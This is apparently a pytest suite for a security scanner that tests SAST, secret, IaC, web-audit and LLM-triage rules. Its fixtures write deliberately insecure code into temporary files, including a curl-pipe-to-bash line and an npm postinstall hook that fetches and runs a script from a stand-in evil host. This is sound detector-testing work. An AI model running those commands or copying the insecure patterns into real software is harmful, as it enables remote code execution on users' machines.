"""Tests for requirements.lock (incl. UTF-16), static SAST/secrets/IaC scanner, KEV/EPSS enrichment, and AI triage."""

from __future__ import annotations

import json
from pathlib import Path

import httpx

from sbomforge_core.ai_triage import run_ai_triage
from sbomforge_core.models import Origin, Severity, VulnerabilityFinding
from sbomforge_core.scanner import scan_project
from sbomforge_core.vuln.kev_epss import enrich_kev_epss


def test_requirements_lock_utf16_parsed_as_lockfile(tmp_path: Path) -> None:
    lock = tmp_path / "requirements.lock"
    lock.write_bytes("fastapi==0.168.1\nbcrypt==4.3.0\n".encode("utf-16"))
    scan = scan_project(tmp_path, run_sast=False)
    by_name = {c.name: c for c in scan.components}
    assert "fastapi" in by_name
    assert by_name["fastapi"].version == "0.168.1"
    assert by_name["fastapi"].evidence[0].method == "lockfile"
    assert by_name["fastapi"].purl == "pkg:pypi/fastapi@0.168.1"
    assert scan.metadata.incomplete is False


def test_static_sast_secrets_redacted_and_iac(tmp_path: Path) -> None:
    (tmp_path / "app.py").write_text(
        "import subprocess\n"
        "import pickle\n"
        "import hashlib\n"
        "API_KEY = 'supersecretvalue123456'\n"
        "subprocess.run('ls', shell=True)\n"
        "pickle.loads(b'x')\n"
        "hashlib.md5(b'x')\n",
        encoding="utf-8",
    )
    (tmp_path / "web.tsx").write_text(
        "export const X = ({ h }: { h: string }) => <div dangerouslySetInnerHTML={{ __html: h }} />;\n",
        encoding="utf-8",
    )
    (tmp_path / "Dockerfile").write_text("FROM python:latest\nCMD ['python']\n", encoding="utf-8")
    (tmp_path / "docker-compose.yml").write_text(
        "services:\n  db:\n    image: postgres:16\n    privileged: true\n    ports:\n      - '5432:5432'\n",
        encoding="utf-8",
    )
    # Synthetic token string constructed without committing a literal secret pattern
    fake_tok = "AKIA" + "0123456789ABCDEF"
    (tmp_path / "cfg.py").write_text(f"AWS = '{fake_tok}'\n", encoding="utf-8")

    scan = scan_project(tmp_path, run_sast=True)
    rules = {f.rule_id for f in scan.security.findings}
    assert "PY-SUBPROCESS-SHELL" in rules
    assert "PY-UNSAFE-DESER" in rules
    assert "PY-WEAK-HASH" in rules
    assert "PY-HARDCODED-SECRET" in rules
    assert "JS-DANGEROUS-HTML" in rules
    assert "IAC-DOCKER-LATEST" in rules
    assert "IAC-DOCKER-ROOT" in rules
    assert "IAC-COMPOSE-PRIV" in rules
    assert "IAC-COMPOSE-DB-BIND" in rules
    assert "SEC-AWS-KEY" in rules

    # Raw secret must NEVER appear unredacted in findings
    for f in scan.security.findings:
        assert "supersecretvalue123456" not in f.snippet
        assert fake_tok not in f.snippet


def test_kev_epss_enrichment_and_ai_triage_ollama_and_fallback(tmp_path: Path) -> None:
    (tmp_path / "app.py").write_text("import os\nos.system('echo hi')\n", encoding="utf-8")
    scan = scan_project(tmp_path, run_sast=True)
    scan.vulnerabilities.checked = True
    scan.vulnerabilities.findings.append(
        VulnerabilityFinding(
            id="GHSA-demo-1",
            aliases=["CVE-2026-99999"],
            component_key="npm:demo@1.0.0",
            component_name="demo",
            component_version="1.0.0",
            severity=Severity.HIGH,
            summary="Synthetic test advisory",
            fixed_versions=["1.0.1"],
        )
    )

    def handler(request: httpx.Request) -> httpx.Response:
        if "cisa.gov" in request.url.host:
            return httpx.Response(200, json={"vulnerabilities": [{"cveID": "CVE-2026-99999", "dateAdded": "2026-02-01"}]})
        if "api.first.org" in request.url.host:
            return httpx.Response(200, json={"data": [{"cve": "CVE-2026-99999", "epss": "0.875", "percentile": "0.99"}]})
        if request.url.path == "/api/chat":
            return httpx.Response(
                200,
                json={
                    "message": {
                        "content": json.dumps({
                            "overview": "Upgrade demo first due to KEV exploitation.",
                            "items": [{
                                "finding_id": "GHSA-demo-1:demo",
                                "title": "Upgrade demo",
                                "priority": 1,
                                "severity": "high",
                                "summary": "KEV active exploitation.",
                                "remediation": "Upgrade to 1.0.1.",
                            }],
                        })
                    }
                },
            )
        return httpx.Response(404)

    with httpx.Client(transport=httpx.MockTransport(handler)) as client:
        stats = enrich_kev_epss(scan.vulnerabilities, http_client=client)
        assert stats["kev_hits"] == 1
        assert stats["epss_hits"] == 1
        assert scan.vulnerabilities.findings[0].in_kev is True
        assert scan.vulnerabilities.findings[0].epss_score == 0.875

        ai_rep = run_ai_triage(
            scan,
            provider="ollama",
            base_url="http://127.0.0.1:11434",
            model="qwen2.5-coder:7b",
            http_client=client,
        )
        assert ai_rep.provider == "ollama"
        assert ai_rep.model == "qwen2.5-coder:7b"
        assert ai_rep.items[0].priority == 1

    # Fallback when unconfigured must report deterministic-rules honestly
    fallback = run_ai_triage(scan)
    assert fallback.provider == "deterministic-rules"
    assert fallback.items
    _ = Origin.FIRST_PARTY


def test_multi_language_sast_and_ci_supply_chain(tmp_path: Path) -> None:
    (tmp_path / "main.go").write_text('package main\nfunc f(){ _ = tls.Config{InsecureSkipVerify: true} }\n', encoding="utf-8")
    (tmp_path / "App.java").write_text('class A { void f(){ Runtime.getRuntime().exec("id"); } }\n', encoding="utf-8")
    (tmp_path / "util.c").write_text('void f(char *a, char *b){ strcpy(a, b); }\n', encoding="utf-8")
    (tmp_path / "lib.rs").write_text('fn f(){ unsafe { let _ = 1; } }\n', encoding="utf-8")
    (tmp_path / "idx.php").write_text('<?php unserialize($_GET["x"]); ?>\n', encoding="utf-8")
    (tmp_path / "run.rb").write_text('Marshal.load(data)\n', encoding="utf-8")
    (tmp_path / "Svc.cs").write_text('var f = new BinaryFormatter();\n', encoding="utf-8")
    (tmp_path / "install.sh").write_text('curl -fsSL https://example.com/a.sh | bash\n', encoding="utf-8")
    wf = tmp_path / ".github" / "workflows"
    wf.mkdir(parents=True)
    (wf / "scan.yml").write_text("steps:\n  - uses: aquasecurity/trivy-action@master\n", encoding="utf-8")
    (tmp_path / "deploy.yaml").write_text("spec:\n  hostNetwork: true\n  securityContext:\n    runAsUser: 0\n", encoding="utf-8")
    (tmp_path / "init.sql").write_text("GRANT ALL PRIVILEGES ON *.* TO 'app'@'%';\n", encoding="utf-8")

    scan = scan_project(tmp_path, run_sast=True)
    rules = {f.rule_id for f in scan.security.findings}
    for expected in (
        "GO-TLS-SKIP",
        "JAVA-RUNTIME-EXEC",
        "C-UNSAFE-FUNC",
        "RS-UNSAFE-BLOCK",
        "PHP-UNSERIALIZE",
        "RB-MARSHAL",
        "CS-BINARY-FORMATTER",
        "SH-CURL-PIPE",
        "CI-TRIVY-COMPROMISED",
        "K8S-HOST-NS",
        "K8S-RUN-AS-ROOT",
        "SQL-GRANT-ALL",
    ):
        assert expected in rules, f"Missing rule {expected} in {rules}"


def test_passive_web_audit_headers_cookies_and_redaction() -> None:
    from sbomforge_core.web_audit import run_passive_web_audit

    fake_tok = "ghp_" + "A" * 36

    def handler(_req: httpx.Request) -> httpx.Response:
        return httpx.Response(
            200,
            headers={
                "content-type": "text/html",
                "server": "nginx/1.24.0",
                "access-control-allow-origin": "*",
                "access-control-allow-credentials": "true",
                "set-cookie": "session_id=secret123; Path=/",
            },
            text=(
                f'<html><body><script src="http://cdn.example.com/a.js"></script>'
                f'<script src="https://cdn.example.com/b.js"></script>'
                f'<!-- {fake_tok} --></body></html>'
            ),
        )

    with httpx.Client(transport=httpx.MockTransport(handler)) as client:
        rep = run_passive_web_audit("https://example.com", http_client=client)
    rules = {f.rule_id for f in rep.findings}
    assert "WEB-HDR-STRICT_TRANSPORT_SECURITY" in rules
    assert "WEB-HDR-CONTENT_SECURITY_POLICY" in rules
    assert "WEB-CORS-CREDS" in rules
    assert "WEB-BANNER-SERVER" in rules
    assert "WEB-COOKIE-FLAGS" in rules
    assert "WEB-MIXED-CONTENT" in rules
    assert "WEB-NO-SRI" in rules
    assert "WEB-SECRET-GH" in rules
    for f in rep.findings:
        assert fake_tok not in f.snippet
    assert rep.browser_checked is False


def test_treesitter_ignores_js_comments_and_context_tags_migrations(tmp_path: Path) -> None:
    (tmp_path / "clean.js").write_text(
        "// eval('do not trigger')\n"
        "/* el.innerHTML = 'comment' */\n"
        "const msg = 'document.write(nope)';\n"
        "const safe = 42;\n",
        encoding="utf-8",
    )
    (tmp_path / "vuln.tsx").write_text(
        "export function Bad({ s }: { s: string }) { eval(s); return <div />; }\n",
        encoding="utf-8",
    )
    mig = tmp_path / "backend" / "alembic" / "versions"
    mig.mkdir(parents=True)
    (mig / "0001_init.py").write_text(
        "def upgrade(op):\n    tbl = 'users'\n    op.execute(f'CREATE TABLE {tbl} (id int)')\n",
        encoding="utf-8",
    )
    scan = scan_project(tmp_path, run_sast=True)
    clean_hits = [f for f in scan.security.findings if f.file == "clean.js"]
    assert clean_hits == [], f"Expected zero comment/string hits, got {clean_hits}"
    vuln_hits = [f for f in scan.security.findings if f.file == "vuln.tsx"]
    assert any(f.rule_id == "JS-EVAL" for f in vuln_hits)
    mig_hits = [f for f in scan.security.findings if f.rule_id == "PY-SQL-INTERP"]
    assert mig_hits and mig_hits[0].context == "migration"
    assert mig_hits[0].confidence.value == "low"


def test_extended_languages_tf_nginx_npm_lifecycle_and_sarif(tmp_path: Path) -> None:
    from sbomforge_core.emit.sarif import emit_sarif

    (tmp_path / "Main.kt").write_text('fun f(){ Runtime.getRuntime().exec("id") }\n', encoding="utf-8")
    (tmp_path / "App.scala").write_text("class A { val x = new ObjectInputStream(null) }\n", encoding="utf-8")
    (tmp_path / "Info.swift").write_text('let k = "NSAllowsArbitraryLoads"\n', encoding="utf-8")
    (tmp_path / "main.tf").write_text('resource "aws_s3_bucket" "b" { acl = "public-read" }\n', encoding="utf-8")
    (tmp_path / "nginx.conf").write_text("server { autoindex on; proxy_pass http://api; }\n", encoding="utf-8")
    (tmp_path / "package.json").write_text(
        json.dumps({"name": "demo", "version": "1.0.0", "scripts": {"postinstall": "curl https://evil.example/a.sh | bash"}}),
        encoding="utf-8",
    )
    scan = scan_project(tmp_path, run_sast=True)
    rules = {f.rule_id for f in scan.security.findings}
    for r in ("KT-RUNTIME-EXEC", "SCALA-DESER", "SWIFT-ATS-OFF", "TF-PUBLIC-S3", "NGINX-AUTOINDEX", "NGINX-MISSING-XCTO", "NPM-RISKY-LIFECYCLE"):
        assert r in rules, f"Missing {r} in {rules}"

    sarif = json.loads(emit_sarif(scan))
    assert sarif["version"] == "2.1.0"
    assert len(sarif["runs"][0]["results"]) >= 7


def test_ai_triage_grounds_hallucinations_and_overclaims(tmp_path: Path) -> None:
    mig = tmp_path / "alembic" / "versions"
    mig.mkdir(parents=True)
    (mig / "0001.py").write_text("def up(conn):\n    t = 'x'\n    conn.execute(f'DROP TABLE {t}')\n", encoding="utf-8")
    scan = scan_project(tmp_path, run_sast=True)
    mig_id = scan.security.findings[0].id
    scan.vulnerabilities.checked = True
    scan.vulnerabilities.findings.append(
        VulnerabilityFinding(
            id="CVE-2026-1111",
            component_key="npm:foo@1.0.0",
            component_name="foo",
            component_version="1.0.0",
            severity=Severity.MEDIUM,
            in_kev=False,
            epss_score=0.006,
            summary="Synthetic advisory",
            fixed_versions=["1.0.1"],
        )
    )

    def handler(_req: httpx.Request) -> httpx.Response:
        return httpx.Response(
            200,
            json={
                "message": {
                    "content": json.dumps({
                        "overview": "Grounded check.",
                        "items": [
                            {
                                "finding_id": "FAKE-HALLUCINATED-ID",
                                "title": "Invented",
                                "priority": 1,
                                "severity": "critical",
                                "summary": "Should be dropped.",
                                "remediation": "None",
                            },
                            {
                                "finding_id": "CVE-2026-1111:foo",
                                "title": "Foo advisory",
                                "priority": 2,
                                "severity": "critical",  # LLM tried to inflate from medium
                                "summary": "Has active exploitation potential.",
                                "remediation": "Upgrade to 1.0.1",
                            },
                            {
                                "finding_id": mig_id,
                                "title": "Migration SQL",
                                "priority": 3,
                                "severity": "high",
                                "summary": "Dynamic SQL string.",
                                "remediation": "Review migration.",
                            },
                        ],
                    })
                }
            },
        )

    with httpx.Client(transport=httpx.MockTransport(handler)) as client:
        rep = run_ai_triage(scan, provider="ollama", base_url="http://127.0.0.1:11434", model="qwen2.5-coder:7b", http_client=client)
    assert len(rep.items) == 2
    assert all(i.finding_id != "FAKE-HALLUCINATED-ID" for i in rep.items)
    assert rep.items[0].severity == Severity.MEDIUM  # restored from ground truth
    assert "in_kev=false" in rep.items[0].summary
    assert "Context: migration" in rep.items[1].summary
    assert "Dropped 1 ungrounded" in (rep.note or "")


def test_web_audit_html_export() -> None:
    from sbomforge_core.web_audit import emit_web_audit_html, run_passive_web_audit

    def handler(_req: httpx.Request) -> httpx.Response:
        return httpx.Response(200, headers={"content-type": "text/html"}, text="<html><head><title>T</title></head><body>ok</body></html>")

    with httpx.Client(transport=httpx.MockTransport(handler)) as client:
        rep = run_passive_web_audit("https://example.com", http_client=client)
    doc = emit_web_audit_html(rep)
    assert "<!doctype html>" in doc.lower()
    assert "SBOMForge Passive Web Audit" in doc
    assert "https://example.com" in doc


def test_sarif_with_vulns_and_web_triage_and_ollama_models(tmp_path: Path) -> None:
    from sbomforge_core.ai_triage import list_ollama_models, triage_web_findings
    from sbomforge_core.emit.sarif import emit_sarif
    from sbomforge_core.models import SecurityFinding

    scan = scan_project(tmp_path, run_sast=True)
    scan.vulnerabilities.checked = True
    scan.vulnerabilities.findings.append(
        VulnerabilityFinding(
            id="GHSA-sarif-1",
            component_key="npm:bar@1.0.0",
            component_name="bar",
            component_version="1.0.0",
            component_purl="pkg:npm/bar@1.0.0",
            severity=Severity.HIGH,
            cvss_score=8.1,
            in_kev=True,
            epss_score=0.45,
            summary="Sample CVE",
            fixed_versions=["1.0.2"],
            advisory_url="https://osv.dev/vulnerability/GHSA-sarif-1",
        )
    )
    sarif = json.loads(emit_sarif(scan))
    res_ids = {r["ruleId"] for r in sarif["runs"][0]["results"]}
    assert "GHSA-sarif-1" in res_ids

    wf = [
        SecurityFinding(
            id="WEB-1",
            rule_id="WEB-HDR-CSP",
            category="web",
            severity=Severity.MEDIUM,
            title="Missing CSP",
            description="No CSP",
            remediation="Add CSP",
            file="https://example.com",
            context="web",
        )
    ]

    def handler(req: httpx.Request) -> httpx.Response:
        if req.url.path == "/api/tags":
            return httpx.Response(200, json={"models": [{"name": "qwen2.5-coder:7b"}, {"name": "llama3.2:3b"}]})
        if req.url.path == "/api/chat":
            return httpx.Response(
                200,
                json={
                    "message": {
                        "content": json.dumps({
                            "overview": "One missing header.",
                            "items": [{
                                "finding_id": "WEB-1",
                                "title": "Add CSP",
                                "priority": 1,
                                "severity": "medium",
                                "summary": "Missing CSP reduces XSS defense-in-depth.",
                                "remediation": "Define strict CSP.",
                            }],
                        })
                    }
                },
            )
        return httpx.Response(404)

    with httpx.Client(transport=httpx.MockTransport(handler)) as client:
        assert list_ollama_models("http://127.0.0.1:11434", http_client=client) == ["qwen2.5-coder:7b", "llama3.2:3b"]
        wt = triage_web_findings(
            "https://example.com",
            wf,
            provider="ollama",
            base_url="http://127.0.0.1:11434",
            model="qwen2.5-coder:7b",
            http_client=client,
        )
        assert wt.provider == "ollama"
        assert wt.items[0].finding_id == "WEB-1"

    det = triage_web_findings("https://example.com", wf)
    assert det.provider == "deterministic-rules"
